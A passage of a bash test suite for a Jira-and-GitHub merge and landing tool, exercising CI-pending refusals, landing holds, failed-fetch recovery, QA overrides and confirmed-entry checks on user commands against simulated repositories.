setenv JST_CI_REQUIRED ci.yml; ctl run acme/parent "$(tip parent feature/XX-6-held)" ci.yml in_progress
ctl entry 10 XX-6 merge policy s10; out=$(la 10 s10 merge XX-6 --role reviewer)   # an entry per call: the CI wait makes a new one
is "14. JSW-92: CI still running on the head: refused with ci=pending <slug>#<n> <head>, nothing merged" \
  "$(field "$out" exit) $(field "$out" ci) $(pr_state acme/parent 33)" "1 pending acme/parent#33 $(tip parent feature/XX-6-held | cut -c1-12) OPEN"
contract_is repos-merge merge-ci-pending "$(printf '%s\n' "$out" | grep -v '^repos:' | sed "s/$(tip parent feature/XX-6-held | cut -c1-12)/456789abcdef/g")"
setenv JST_CI_REQUIRED ""

mkworld j5 app; ctl issue XX-5 Task "The fix"; B5=feature/XX-5-the-fix
push_change app "$B5" fix5.txt fix >/dev/null; ctl pr acme/app 11 "$B5" development; okd "$(tip app "$B5")"
push_change parent "$B5" root5.txt r >/dev/null; ctl pr acme/parent 4 "$B5" development; okd "$(tip parent "$B5")"
out=$(us "$MAIN" merge XX-5)
is "14. user.sh merge with members: the member PR first, the lander, the root's PR last; merged" \
  "$(field "$out" state) $(field "$out" exit); $(merges); $(git --git-dir "$R/parent.git" ls-tree development app | awk '{ print substr($3, 1, 12) }')" \
  "merged 0; acme/app#11 acme/parent#4; $(merge_of acme/app 11)"
L5=$(field "$out" landed)
contract_is user-commands merge-members "$(printf '%s\n' "$out" | sed "s/$(merge_of acme/app 11)/0123456789ab/; s/$(merge_of acme/parent 4)/fedcba987654/; s/${L5}/89abcdef0123/")"
# review run 575: the app's landing of a workspace stops on the landing PR's CI (the lander's new head has no run yet) and
# still names the lander's commit (landed=), so the app's next check knows it from a head pushed by someone else
mkworld j5c app; ctl issue XX-5 Task "The fix"; B5=feature/XX-5-the-fix
push_change app "$B5" fix5.txt fix >/dev/null; ctl pr acme/app 11 "$B5" development; okd "$(tip app "$B5")"
push_change parent "$B5" root5.txt r >/dev/null; ctl pr acme/parent 4 "$B5" development; H4=$(tip parent "$B5"); okd "$H4"
setenv JST_CI_REQUIRED ci.yml; ctl run acme/parent "$H4" ci.yml completed success
ctl entry 11 XX-5 merge policy s11; out=$(la 11 s11 merge XX-5 --role reviewer)
L5=$(tip parent "$B5")
is "14. review run 575: the app's landing, the member merged, the lander committed, stopped on the landing PR's CI: landed= names the lander's commit" \
  "$(field "$out" exit) $(field "$out" landed) $(field "$out" ci) $(merges) $(git --git-dir "$R/parent.git" rev-parse "$L5^1")" \
  "1 ${L5:0:12} pending acme/parent#4 ${L5:0:12} acme/app#11 $H4"
contract_is repos-merge merge-landed-ci-pending "$(printf '%s\n' "$out" | grep -v '^repos:' | sed "s/$(merge_of acme/app 11)/0123456789ab/; s/${L5:0:12}/89abcdef0123/g")"
ctl run acme/parent "$L5" ci.yml completed success; ctl entry 12 XX-5 merge policy s12; out=$(la 12 s12 merge XX-5 --role reviewer)
is "  …merged again once it passes: the landing PR merges, nothing landed by this call" \
  "$(field "$out" exit) $(field "$out" state) $(field "$out" landed) $(merges)" "0 merged - acme/app#11 acme/parent#4"
setenv JST_CI_REQUIRED ""

# --- item 1018: a read that fails once PRs have merged never makes the answer "nothing done": the set merged is merged,
# exit 0, after= what failed; a part of it merged is named (check-landing-ends.sh has the endings no fetch reaches) -----
LOCKSAYS="error: cannot lock ref 'refs/remotes/origin/development': is at 2185bcd9 but expected 7df7346f"
nfailed() { cat "$FAKE_STATE/fetch-failed" 2>/dev/null || echo 0; }
mkmerge() { mkworld "$1"; ctl issue XX-5 Task "The fix"; B5=feature/XX-5-the-fix
            push_change parent "$B5" fix.txt fix >/dev/null; ctl pr acme/parent 31 "$B5" development; okd "$(tip parent "$B5")"
            ctl jstatus XX-5 "In Review"; ctl entry 7 XX-5 merge user s7; }
mkmerge j5f
out=$(FAKE_GIT_MERGED=1 FAKE_GIT_TIMES=1 FAKE_GIT_SAYS="$LOCKSAYS" la 7 s7 merge XX-5 --role reviewer)
is "14. item 1018: the fetch after the last merge lost a ref's lock once: fetched again, merged, nothing to tell" \
  "$(nfailed) $(field "$out" state) $(field "$out" exit) $(printf '%s\n' "$out" | grep -c '^after=\|^error=') $(printf '%s\n' "$out" | grep -c '^notice=XX-5 ready-for-done') $(merges)" \
  "1 merged 0 0 1 acme/parent#31"
mkmerge j5g
out=$(FAKE_GIT_MERGED=1 FAKE_GIT_TIMES=1 la 7 s7 merge XX-5 --role reviewer)
is "  …it failed for real, once: not fetched again, merged all the same, advance's own read complete" \
  "$(nfailed) $(field "$out" state) $(field "$out" exit) $(printf '%s\n' "$out" | grep -c '^after=\|^error=') $(printf '%s\n' "$out" | grep -c '^notice=XX-5 ready-for-done') $(merges)" \
  "1 merged 0 0 1 acme/parent#31"
mkmerge j5h
out=$(FAKE_GIT_MERGED=1 la 7 s7 merge XX-5 --role reviewer)
is "  …every fetch after it failed: merged, exit 0, after= saying what failed, never error=" \
  "$(field "$out" state) $(field "$out" exit) $(printf '%s\n' "$out" | grep -c '^after=') $(printf '%s\n' "$out" | grep -c '^error=\|nothing done') $(merges)" \
  "merged 0 1 0 acme/parent#31"
contract_is repos-merge merge-after-failed "$(printf '%s\n' "$out" | grep -v '^repos:' | sed "s/$(merge_of acme/parent 31)/89abcdef0123/")"
out=$(us "$MAIN" merge XX-5)
is "  …run again: merged already, nothing merged twice" "$(field "$out" state) $(field "$out" exit) $(merges)" "merged 0 acme/parent#31"
mkworld j5i app; ctl issue XX-5 Task "The fix"; B5=feature/XX-5-the-fix
push_change app "$B5" fix5.txt fix >/dev/null; ctl pr acme/app 11 "$B5" development; okd "$(tip app "$B5")"
push_change parent "$B5" root5.txt r >/dev/null; ctl pr acme/parent 4 "$B5" development; okd "$(tip parent "$B5")"
ctl entry 13 XX-5 merge policy s13; out=$(FAKE_GIT_MERGED=1 la 13 s13 merge XX-5 --role reviewer)
is "14. item 1018: the member merged, the read after it failed: exit 4, the member's PR named as merged, the landing PR open" \
  "$(field "$out" exit) $(field "$out" merged | cut -d' ' -f1,2) $(field "$out" error | grep -c 'acme/app#11 merged') $(printf '%s\n' "$out" | grep -c 'nothing done') $(pr_state acme/parent 4)" \
  "4 app acme/app#11 1 0 OPEN"
contract_is repos-merge merge-partly-unknown "$(printf '%s\n' "$out" | grep -v '^repos:' | sed "s/$(merge_of acme/app 11)/0123456789ab/")"
ctl entry 14 XX-5 merge policy s14; out=$(la 14 s14 merge XX-5 --role reviewer)
is "  …run again: only the rest, the lander and the landing PR" \
  "$(field "$out" exit) $(field "$out" state) $(field "$out" merged | cut -d' ' -f2) $(merges)" "0 merged acme/parent#4 acme/app#11 acme/parent#4"

# --- 251: the hold in a single repo, taken and released by user.sh land as the lander does (both layouts) ---------------
QWT=""; mkworld j6; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
qsetenv JST_QA required; setenv JST_STORY_QA_ON_REFRESH hold
adv XX-40 assigner >/dev/null
push_change parent feature/XX-41-the-first root.txt first >/dev/null
ctl pr acme/parent 41 feature/XX-41-the-first "$SB"; okd "$(tip parent feature/XX-41-the-first)"; ctl merge acme/parent 41 >/dev/null
ctl status "$(tip parent "$SB")" jsw/qa success "v1 passed · round 1 · run app:2"
ctl pr acme/parent 30 "$SB" development; okd "$(tip parent "$SB")"
push_change parent development notes.txt "another issue's work" >/dev/null
is "14. 251: a single repo's story, Land due, development moved: repos.sh land has nothing to land, takes no hold" \
  "$(field "$(lab XX-40)" result) $(nlocks)" "nothing 0"
S30=$(tip parent "$SB"); out=$(us "$MAIN" land XX-40)
is "14. 251: user.sh land, JST_STORY_QA_ON_REFRESH=hold: refreshed (R5), the landing lock held for the story, QA due again" \
  "$(field "$out" refreshed) $(hold_of) $(field "$out" state) $(field "$out" exit) $(pr_state acme/parent 30)" "yes XX-40 qa 0 OPEN"
ctl issue XX-5 Task "The fix"; push_change parent feature/XX-5-the-fix fix.txt fix >/dev/null
ctl pr acme/parent 31 feature/XX-5-the-fix development; okd "$(tip parent feature/XX-5-the-fix)"
out=$(us "$MAIN" merge XX-5)
is "  …another issue's merge meanwhile: refused, the hold named, nothing merged" \
  "$(field "$out" exit) $(printf '%s\n' "$out" | grep -c 'held for XX-40') $(pr_state acme/parent 31)" "1 1 OPEN"
adv XX-40 assigner >/dev/null; QWT="$WT/worktree-XX-40"; cp "$MAIN/.jst/jira-sdlc-tools.local.env" "$QWT/.jst/" 2>/dev/null
out=$(us "$MAIN" land XX-40)
is "  …QA not run again on the refreshed head: refused (JST_QA=required), the hold kept" "$(field "$out" exit) $(field "$out" state) $(hold_of)" "1  XX-40"
(cd "$QWT" && JSW_RUN=640 bash "$P/repos.sh" record qa passed --role reviewer >/dev/null 2>&1)
out=$(us "$MAIN" land XX-40)
is "  …QA passed again (the approval kept over the clean refresh): user.sh land merges the story, the hold released" \
  "$(field "$out" qa) $(field "$out" state) $(field "$out" exit) $(pr_state acme/parent 30) $(nlocks)" "passed merged 0 MERGED 0"
out=$(us "$MAIN" merge XX-5)
is "  …the other issue merges now" "$(field "$out" state) $(pr_state acme/parent 31)" "merged MERGED"

# JSW-115 2c (run 555): R5's push refused under user.sh land, then the next read fails on a member's checkout (a refusal,
# mc_read's exit): the hold its refused refresh took is dropped, and the error says so. Before: left in place, silent.
QWT=""; mkworld j6x app; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
qsetenv JST_QA required; setenv JST_STORY_QA_ON_REFRESH hold
rp "$MAIN" cut XX-40 --role assigner --add app >/dev/null; adv XX-40 assigner >/dev/null
push_change app feature/XX-41-the-first README.md first >/dev/null
ctl pr acme/app 12 feature/XX-41-the-first "$SB"; okd "$(tip app feature/XX-41-the-first)"
ctl merge acme/app 12 >/dev/null; land_merge XX-41
for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/qa success "v1 passed · round 1 · run app:2"; done
ctl pr acme/app 20 "$SB" development; ctl pr acme/parent 30 "$SB" development
for r in parent app; do okd "$(tip "$r" "$SB")"; done
push_change parent development notes.txt "another issue's work" >/dev/null
AGIT=$(cat "$MAIN/app/.git")
cat > "$R/parent.git/hooks/pre-receive" <<HOOK
#!/bin/sh
while read o n r; do
  if [ "\$r" = refs/heads/$SB ] && [ -f "$W/block" ]; then rm "$W/block"; echo "gitdir: $W/nowhere" > "$MAIN/app/.git"; exit 1; fi
done
HOOK
chmod +x "$R/parent.git/hooks/pre-receive"; touch "$W/block"
out=$(us "$MAIN" land XX-40); rm -f "$R/parent.git/hooks/pre-receive"; printf '%s\n' "$AGIT" > "$MAIN/app/.git"
is "14. JSW-115 2c: user.sh land, R5's push refused, then a member's checkout unreadable: refused, the hold it took dropped, said" \
  "$(field "$out" exit) $(hold_of)-$(nlocks) $(field "$out" error | grep -c "git can't read app's checkout.*the landing hold it took for XX-40 was dropped")" \
  "1 -0 1"
# JSW-115 2d: the first attempt pushes the member and has its root push refused; the later ones write nothing (the member
# current, the root refused again). The member's new head needs QA again, so the hold is kept, and said: no later
# attempt drops what an earlier one's push still needs (refresh_act resets RF_DID each time).
QWT=""; mkworld j6y app; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
qsetenv JST_QA required; setenv JST_STORY_QA_ON_REFRESH hold
rp "$MAIN" cut XX-40 --role assigner --add app >/dev/null; adv XX-40 assigner >/dev/null
push_change app feature/XX-41-the-first README.md first >/dev/null
ctl pr acme/app 12 feature/XX-41-the-first "$SB"; okd "$(tip app feature/XX-41-the-first)"
ctl merge acme/app 12 >/dev/null; land_merge XX-41
for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/qa success "v1 passed · round 1 · run app:2"; done
ctl pr acme/app 20 "$SB" development; ctl pr acme/parent 30 "$SB" development
for r in parent app; do okd "$(tip "$r" "$SB")"; done
pointer development app "$(push_change app development app-notes.txt "another issue's app work")"
A20=$(tip app "$SB")
printf '#!/bin/sh\nwhile read o n r; do [ "$r" = refs/heads/%s ] && exit 1; done; exit 0\n' "$SB" > "$R/parent.git/hooks/pre-receive"; chmod +x "$R/parent.git/hooks/pre-receive"
out=$(us "$MAIN" land XX-40); rm -f "$R/parent.git/hooks/pre-receive"
is "14. JSW-115 2d: user.sh land, the member refreshed, the root's push refused every attempt: refused, the hold kept for the member's new head, said" \
  "$(field "$out" exit) $([ "$(tip app "$SB")" != "$A20" ] && echo app-pushed) $(hold_of) $(field "$out" error | grep -c 'the landing hold it took for XX-40 is kept')" \
  "1 app-pushed XX-40 1"

# R5's push refused under user.sh land (round 2's finding): retried as the lander does; refused every time, the hold it
# took is dropped and the error says so (no other issue's merge refused for the TTL by a refresh that never happened).
QWT=""; mkworld j6r; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
qsetenv JST_QA required; setenv JST_STORY_QA_ON_REFRESH hold
adv XX-40 assigner >/dev/null
push_change parent feature/XX-41-the-first root.txt first >/dev/null
ctl pr acme/parent 41 feature/XX-41-the-first "$SB"; okd "$(tip parent feature/XX-41-the-first)"; ctl merge acme/parent 41 >/dev/null
ctl status "$(tip parent "$SB")" jsw/qa success "v1 passed · round 1 · run app:2"
ctl pr acme/parent 30 "$SB" development; okd "$(tip parent "$SB")"
push_change parent development notes.txt "another issue's work" >/dev/null
printf '#!/bin/sh\nwhile read o n r; do [ "$r" = refs/heads/%s ] && exit 1; done; exit 0\n' "$SB" > "$R/parent.git/hooks/pre-receive"; chmod +x "$R/parent.git/hooks/pre-receive"
S30=$(tip parent "$SB"); out=$(us "$MAIN" land XX-40)
is "14. user.sh land, R5's push refused every time: exit 1, nothing pushed, the hold it took dropped" \
  "$(field "$out" exit) $(field "$out" refreshed) $(tip parent "$SB" | cut -c1-12) $(hold_of)-$(nlocks)" "1 no ${S30:0:12} -0"
is "  …the error says the push was refused, how often, and that the hold was dropped" \
  "$(field "$out" error | grep -c "R5 refresh's push was refused 3 times.*the landing hold it took for XX-40 was dropped")" 1
ctl issue XX-5 Task "The fix"; push_change parent feature/XX-5-the-fix fix.txt fix >/dev/null
ctl pr acme/parent 31 feature/XX-5-the-fix development; okd "$(tip parent feature/XX-5-the-fix)"
is "  …another issue's merge is not refused by it" "$(field "$(us "$MAIN" merge XX-5)" state) $(pr_state acme/parent 31)" "merged MERGED"
printf '#!/bin/sh\nwhile read o n r; do if [ "$r" = refs/heads/%s ] && [ -f %s/block ]; then rm %s/block; exit 1; fi; done\n' "$SB" "$W" "$W" > "$R/parent.git/hooks/pre-receive"
touch "$W/block"; push_change parent development notes2.txt "more work" >/dev/null
out=$(us "$MAIN" land XX-40); rm -f "$R/parent.git/hooks/pre-receive"
is "  …refused once, then pushed: retried, refreshed (R5), the hold taken, QA due again" \
  "$(field "$out" refreshed) $(hold_of) $(field "$out" state) $(field "$out" exit)" "yes XX-40 qa 0"
# Round 3: refused because the story branch moved (a push of the story's own meanwhile): the read after it is no refresh
# any more (its new head unreviewed), so the Land stops there, and the hold its refused refresh took goes with it, said.
QWT=""; mkworld j6m; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
qsetenv JST_QA required; setenv JST_STORY_QA_ON_REFRESH hold
adv XX-40 assigner >/dev/null
push_change parent feature/XX-41-the-first root.txt first >/dev/null
ctl pr acme/parent 41 feature/XX-41-the-first "$SB"; okd "$(tip parent feature/XX-41-the-first)"; ctl merge acme/parent 41 >/dev/null
ctl status "$(tip parent "$SB")" jsw/qa success "v1 passed · round 1 · run app:2"
ctl pr acme/parent 30 "$SB" development; okd "$(tip parent "$SB")"
push_change parent development notes.txt "another issue's work" >/dev/null
# the hook refuses the Land's push once, and moves the story branch (a commit of its own) as it does: outside the
# push's quarantine, where a hook may write a ref
cat > "$R/parent.git/hooks/pre-receive" <<HOOK
#!/bin/sh
while read o n r; do
  if [ "\$r" = refs/heads/$SB ] && [ -f "$W/block" ]; then
    rm "$W/block"
    env -u GIT_QUARANTINE_PATH -u GIT_OBJECT_DIRECTORY -u GIT_ALTERNATE_OBJECT_DIRECTORIES sh -c '
      c=\$(git commit-tree "\$1^{tree}" -p "\$1" -m "the story moved") && git update-ref "refs/heads/$SB" "\$c" "\$1"' - "\$o"
    exit 1
  fi
done
HOOK
chmod +x "$R/parent.git/hooks/pre-receive"; touch "$W/block"
S30=$(tip parent "$SB"); out=$(us "$MAIN" land XX-40); rm -f "$R/parent.git/hooks/pre-receive"
is "14. user.sh land, R5's push refused because the story branch moved: refused, nothing of the Land pushed, no hold left" \
  "$(field "$out" exit) $(field "$out" refreshed) $(git --git-dir "$R/parent.git" log -1 --format=%s "refs/heads/$SB") $(hold_of)-$(nlocks)" \
  "1 no the story moved -0"
is "  …the error names why it stopped and that the hold it took was dropped" \
  "$(field "$out" error | grep -c "the landing hold it took for XX-40 was dropped")" 1
ctl issue XX-5 Task "The fix"; push_change parent feature/XX-5-the-fix fix.txt fix >/dev/null
ctl pr acme/parent 31 feature/XX-5-the-fix development; okd "$(tip parent feature/XX-5-the-fix)"
is "  …another issue's merge is not refused by it" "$(field "$(us "$MAIN" merge XX-5)" state) $(pr_state acme/parent 31)" "merged MERGED"

# D9's reconcile on a story waiting for its Land (round 2's finding): approved and only behind its base (R5, the Land's
# refresh) stays In Review when development moves; changes requested on it while behind: In Progress.
QWT=""; mkworld j6c; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
qsetenv JST_QA required
adv XX-40 assigner >/dev/null
push_change parent feature/XX-41-the-first root.txt first >/dev/null
ctl pr acme/parent 41 feature/XX-41-the-first "$SB"; okd "$(tip parent feature/XX-41-the-first)"; ctl merge acme/parent 41 >/dev/null
ctl status "$(tip parent "$SB")" jsw/qa success "v1 passed · round 1 · run app:2"
ctl pr acme/parent 30 "$SB" development; okd "$(tip parent "$SB")"
adv XX-40 >/dev/null
is "14. D9: a story approved, its Land due: In Review" "$(jst XX-40) $(nx XX-40 state)" "In Review approved"
push_change parent development notes.txt "another issue's work" >/dev/null
out=$(adv XX-40)
is "  …development moves (R5: the Land's refresh): it stays In Review, nothing moved" \
  "$(jst XX-40) $(nx XX-40 state who) $(printf '%s\n' "$out" | grep -c '^did=jira XX-40')" "In Review refresh user 0"
ctl status "$(tip parent "$SB")" jsw/review failure "v1 changes requested · reviewer · run app:9"
out=$(adv XX-40)
is "  …changes requested on it while behind: In Progress" "$(jst XX-40); $(dids "$out" | grep -o 'did=jira XX-40[^;]*')" \
  "In Progress; did=jira XX-40 In Review -> In Progress"

QWT=""; mkworld j7 app; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
qsetenv JST_QA required; setenv JST_STORY_QA_ON_REFRESH hold
rp "$MAIN" cut XX-40 --role assigner --add app >/dev/null; adv XX-40 assigner >/dev/null
push_change app feature/XX-41-the-first README.md first >/dev/null
ctl pr acme/app 12 feature/XX-41-the-first "$SB"; okd "$(tip app feature/XX-41-the-first)"
ctl merge acme/app 12 >/dev/null; land_merge XX-41
for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/qa success "v1 passed · round 1 · run app:2"; done
ctl pr acme/app 20 "$SB" development; ctl pr acme/parent 30 "$SB" development
for r in parent app; do okd "$(tip "$r" "$SB")"; done
push_change parent development notes.txt "another issue's root work" >/dev/null
out=$(us "$MAIN" land XX-40)
is "14. 251, with members: user.sh land under hold: refreshed (R5), the hold taken, QA due again, nothing merged" \
  "$(field "$out" refreshed) $(hold_of) $(field "$out" state) $(field "$out" exit) $(merges)" "yes XX-40 qa 0 "
adv XX-40 assigner >/dev/null; QWT="$WT/worktree-XX-40"; cp "$MAIN/.jst/jira-sdlc-tools.local.env" "$QWT/.jst/" 2>/dev/null
(cd "$QWT" && JSW_RUN=641 bash "$P/repos.sh" record qa passed --role reviewer >/dev/null 2>&1)
for r in parent app; do okd "$(tip "$r" "$SB")"; done
out=$(us "$MAIN" land XX-40)
is "  …QA passed again and approved: the member PR, the lander, the landing PR; merged, the hold released" \
  "$(field "$out" qa) $(field "$out" state) $(field "$out" exit); $(merges); $(nlocks)" "passed merged 0; acme/app#20 acme/parent#30; 0"
contract_is user-commands land "$(printf '%s\n' "$out" | sed "s/$(merge_of acme/app 20)/abcdef012345/; s/$(merge_of acme/parent 30)/fedcba987654/; s/$(field "$out" landed)/89abcdef0123/")"

# --- 254: a root-only story's hold ends with its merge, whoever merged it -------------------------------------------------
QWT=""; mkworld j8 app; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
qsetenv JST_QA required; setenv JST_STORY_QA_ON_REFRESH hold
rp "$MAIN" cut XX-40 --role assigner >/dev/null; adv XX-40 assigner >/dev/null
push_change parent feature/XX-41-the-first root.txt first >/dev/null
ctl pr acme/parent 41 feature/XX-41-the-first "$SB"; ctl merge acme/parent 41 >/dev/null
ctl status "$(tip parent "$SB")" jsw/qa success "v1 passed · round 1 · run app:2"
ctl pr acme/parent 30 "$SB" development; okd "$(tip parent "$SB")"
push_change parent development notes.txt "another issue's root work" >/dev/null
lab XX-40 >/dev/null
adv XX-40 assigner >/dev/null; QWT="$WT/worktree-XX-40"; cp "$MAIN/.jst/jira-sdlc-tools.local.env" "$QWT/.jst/" 2>/dev/null
(cd "$QWT" && JSW_RUN=652 bash "$P/repos.sh" record qa passed --role reviewer >/dev/null 2>&1)
okd "$(tip parent "$SB")"; ctl merge acme/parent 30 >/dev/null   # the app's landing queue: nothing of the plugin runs after
is "14. 254: a root-only story under hold, merged by the app's landing queue: the hold still on origin" "$(hold_of)" XX-40
ctl issue XX-5 Task "The fix"; push_change app feature/XX-5-the-fix fix5.txt fix >/dev/null
ctl pr acme/app 11 feature/XX-5-the-fix development; okd "$(tip app feature/XX-5-the-fix)"; ctl merge acme/app 11 >/dev/null
out=$(lab XX-5)
is "  …the next landing reads the held story merged: the hold ends, it lands" "$(field "$out" result) $(nlocks)" "landed 0"
QWT=""; mkworld j9 app; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40
landing_lock "holder=XX-40's land pid 9" "since=$(date +%s)" "hold=XX-40"
ctl issue XX-5 Task "The fix"; push_change app feature/XX-5-the-fix fix5.txt fix >/dev/null
ctl pr acme/app 11 feature/XX-5-the-fix development; okd "$(tip app feature/XX-5-the-fix)"; ctl merge acme/app 11 >/dev/null
out=$(lab XX-5)
is "  …a hold whose story isn't merged still refuses the next landing" "$(field "$out" result) $(hold_of)" "refused XX-40"
ctl set acme/parent errors boom; out=$(lab XX-5); ctl set acme/parent errors ""
is "  …and one whose story can't be read: not landed, the hold kept (unknown never writes)" "$(field "$out" result | sed 's/^unknown$/refused/') $(hold_of)" "refused XX-40"

# --- the user's story QA decisions through user.sh: confirm-fixes, dismiss, override, release-hold -----------------------
qa_world j10; qsetenv JST_QA required
F1=$( (cd "$QWT" && JSW_RUN=700 bash "$P/repos.sh" record finding XX-60 --text "the total is wrong" --role reviewer 2>/dev/null) | sed -n 's/^finding=\([0-9]*\) .*/\1/p')
F2=$( (cd "$QWT" && JSW_RUN=700 bash "$P/repos.sh" record finding XX-60 --text "the menu overlaps" --role reviewer 2>/dev/null) | sed -n 's/^finding=\([0-9]*\) .*/\1/p')
out=$(us "$MAIN" dismiss XX-60 --finding "$F2" --reason "not this story's")
is "14. user.sh dismiss: the finding dismissed on the story" "$(field "$out" dismissed) $(field "$out" exit)" "$F2 0"
contract_is user-commands dismiss "$(printf '%s\n' "$out" | sed "s/XX-60/XX-40/; s/=$F2$/=10231/; s/^comment=.*/comment=10250/")"
(cd "$QWT" && JSW_RUN=701 bash "$P/repos.sh" record qa failed --role reviewer >/dev/null 2>&1)
out=$(us "$MAIN" override XX-60 --reason "a staging account is missing")
is "14. user.sh override: jsw/qa success on the story's head, the reason on the story" "$(field "$out" recorded | cut -d' ' -f1,3) $(field "$out" exit)" "parent success 0"
contract_is user-commands override "$(printf '%s\n' "$out" | sed "s/XX-60/XX-40/; s/$(tip parent "$QSB" | cut -c1-12)/89abcdef0123/; s/^comment=.*/comment=10251/")"
qa_world j11; qsetenv JST_QA required
F1=$( (cd "$QWT" && JSW_RUN=700 bash "$P/repos.sh" record finding XX-60 --text "the total is wrong" --role reviewer 2>/dev/null) | sed -n 's/^finding=\([0-9]*\) .*/\1/p')
(cd "$QWT" && JSW_RUN=701 bash "$P/repos.sh" record qa failed --role reviewer >/dev/null 2>&1)
out=$(us "$MAIN" land XX-60)
is "14. user.sh land, JST_QA=required and QA failed: refused, the override named" "$(field "$out" exit) $(printf '%s\n' "$out" | grep -c 'user.sh override XX-60')" "1 1"
contract_is user-commands land-qa-required "$(printf '%s\n' "$out" | sed "s/XX-60/XX-40/g; s/$(tip parent "$QSB" | cut -c1-12)/abcdef012345/")"
out=$(us "$MAIN" confirm-fixes XX-60)
FX=$(field "$out" fixes | cut -d' ' -f1)
is "14. user.sh confirm-fixes: the round's fixes feature, the open finding in it" "$(field "$out" fixes | cut -d' ' -f2) $(field "$out" findings) $(field "$out" exit)" "created $F1 0"
contract_is user-commands confirm-fixes "$(printf '%s\n' "$out" | sed "s/XX-60/XX-40/; s/$FX/XX-46/; s/^findings=.*/findings=10231,10240/; s/^comment=.*/comment=10252/")"
out=$(JSW_RUN=9 us "$MAIN" override XX-60 --reason "again")
is "  …inside an app run: refused" "$(field "$out" exit) $(printf '%s\n' "$out" | grep -c 'inside an app run')" "1 1"
out=$(us "$MAIN" release-hold XX-60 --reason "stopped")
is "14. user.sh release-hold: nothing held, said" "$(field "$out" hold) $(field "$out" exit)" "none 0"
# The user's decisions are reachable only through user.sh (round 2: the skills pre-approve repos.sh): repos.sh's own
# verbs refuse without it (exit 2, naming the user.sh command), and inside an app run even with JSW_USER_SH (exit 1).
before=$(rpo "$MAIN" story XX-60 --role reviewer)
for c in "record qa override XX-60 --reason r" "dismiss XX-60 --finding $F1 --reason r" "fixes XX-60" "release-hold XX-60 --reason r"; do
  out=$(rp "$MAIN" $c --role reviewer)
  is "14. repos.sh ${c%% XX-60*}, not through user.sh: refused, the user.sh command named" \
    "$(field "$out" exit) $(printf '%s\n' "$out" | grep -c "is the user's: user.sh ")" "2 1"
  out=$( (cd "$QWT" && JSW_RUN=9 JSW_USER_SH=1 bash "$P/repos.sh" $c --role reviewer; echo "exit=$?") 2>&1)
  is "  …inside an app run (JSW_RUN), even with JSW_USER_SH: refused" "$(field "$out" exit) $(printf '%s\n' "$out" | grep -c '^error=inside an app run')" "1 1"
done
is "  …and nothing changed on the story" "$(rpo "$MAIN" story XX-60 --role reviewer)" "$before"
# The harness's rq runs them as user.sh does (round 3: it kept a JSW_RUN the qa, findings and fixes sweeps export, and
# those sweeps tested the refusal instead of the verb): JSW_RUN dropped, whatever the caller has.
out=$(export JSW_RUN=9; rq "$QWT" release-hold XX-60 --reason r --role reviewer)
is "  …the harness's rq runs them as the user, even under an exported JSW_RUN" "$(field "$out" hold) $(field "$out" exit)" "none 0"
ctl set acme/parent errors boom; out=$(us "$MAIN" merge XX-61); ctl set acme/parent errors ""
contract_is user-commands unknown "$(printf '%s\n' "$out" | sed 's#^error=.*#error=GitHub: acme/app answered with errors (partial data): nothing done, run it again#')"
out=$(us "$MAIN" frobnicate XX-60)
is "14. user.sh: an unknown verb is a usage error (exit 2)" "$(field "$out" exit)" 2

# --- JSW-92: every user command through the app's confirmed entry (contracts/user-entry.txt): one check, the same
# refusals for each (unknown, used, another key's, another command's, a wrong secret, from a conversation, inside an app
# run), nothing changed on the story; then each confirmed one runs, its output after entry=. ---------------------------
qa_world j12; qsetenv JST_QA required
F1=$( (cd "$QWT" && JSW_RUN=700 bash "$P/repos.sh" record finding XX-60 --text "the total is wrong" --role reviewer 2>/dev/null) | sed -n 's/^finding=\([0-9]*\) .*/\1/p')
F2=$( (cd "$QWT" && JSW_RUN=700 bash "$P/repos.sh" record finding XX-60 --text "the menu overlaps" --role reviewer 2>/dev/null) | sed -n 's/^finding=\([0-9]*\) .*/\1/p')
(cd "$QWT" && JSW_RUN=701 bash "$P/repos.sh" record qa failed --role reviewer >/dev/null 2>&1)
before=$(rpo "$MAIN" story XX-60 --role reviewer); n=20
# <command>|<key>|<repos.sh args>
for c in "dismiss|XX-60|dismiss XX-60 --finding $F2 --reason r" "override|XX-60|record qa override XX-60 --reason r" \
         "confirm-fixes|XX-60|fixes XX-60" "release-hold|XX-60|release-hold XX-60 --reason r" "relink|XX-62|relink XX-62 --add XX-61" \
         "merge|XX-61|merge XX-61" "land|XX-60|merge XX-60 --land"; do
  cmd=${c%%|*}; k=${c#*|}; k=${k%%|*}; args=${c##*|}
  n=$((n + 1)); ctl entry "$n" "$k" "$cmd" user "s$n"
  o1=$(ue "$MAIN" 99 "s$n" $args --role reviewer)
  o2=$(ue "$MAIN" "$n" guessed $args --role reviewer)
  o3=$(UE_CONV=c-1 ue "$MAIN" "$n" "s$n" $args --role reviewer)
  o4=$( (cd "$MAIN" && env -u JSW_USER_SH JSW_RUN=9 JSW_URL=http://app.invalid JSW_ENTRY="$n" JSW_ENTRY_SECRET="s$n" bash "$P/repos.sh" $args --role reviewer; echo "exit=$?") 2>&1)
  ctl entry $((n + 100)) XX-99 "$cmd" user "t$n"; o5=$(ue "$MAIN" $((n + 100)) "t$n" $args --role reviewer)
  other=dismiss; [ "$cmd" != dismiss ] || other=override
  ctl entry $((n + 200)) "$k" "$other" user "u$n"; o6=$(ue "$MAIN" $((n + 200)) "u$n" $args --role reviewer)
  ctl entry $((n + 400)) "$k" "$cmd" user "w$n"; ctl entry-used $((n + 400)); o7=$(ue "$MAIN" $((n + 400)) "w$n" $args --role reviewer)
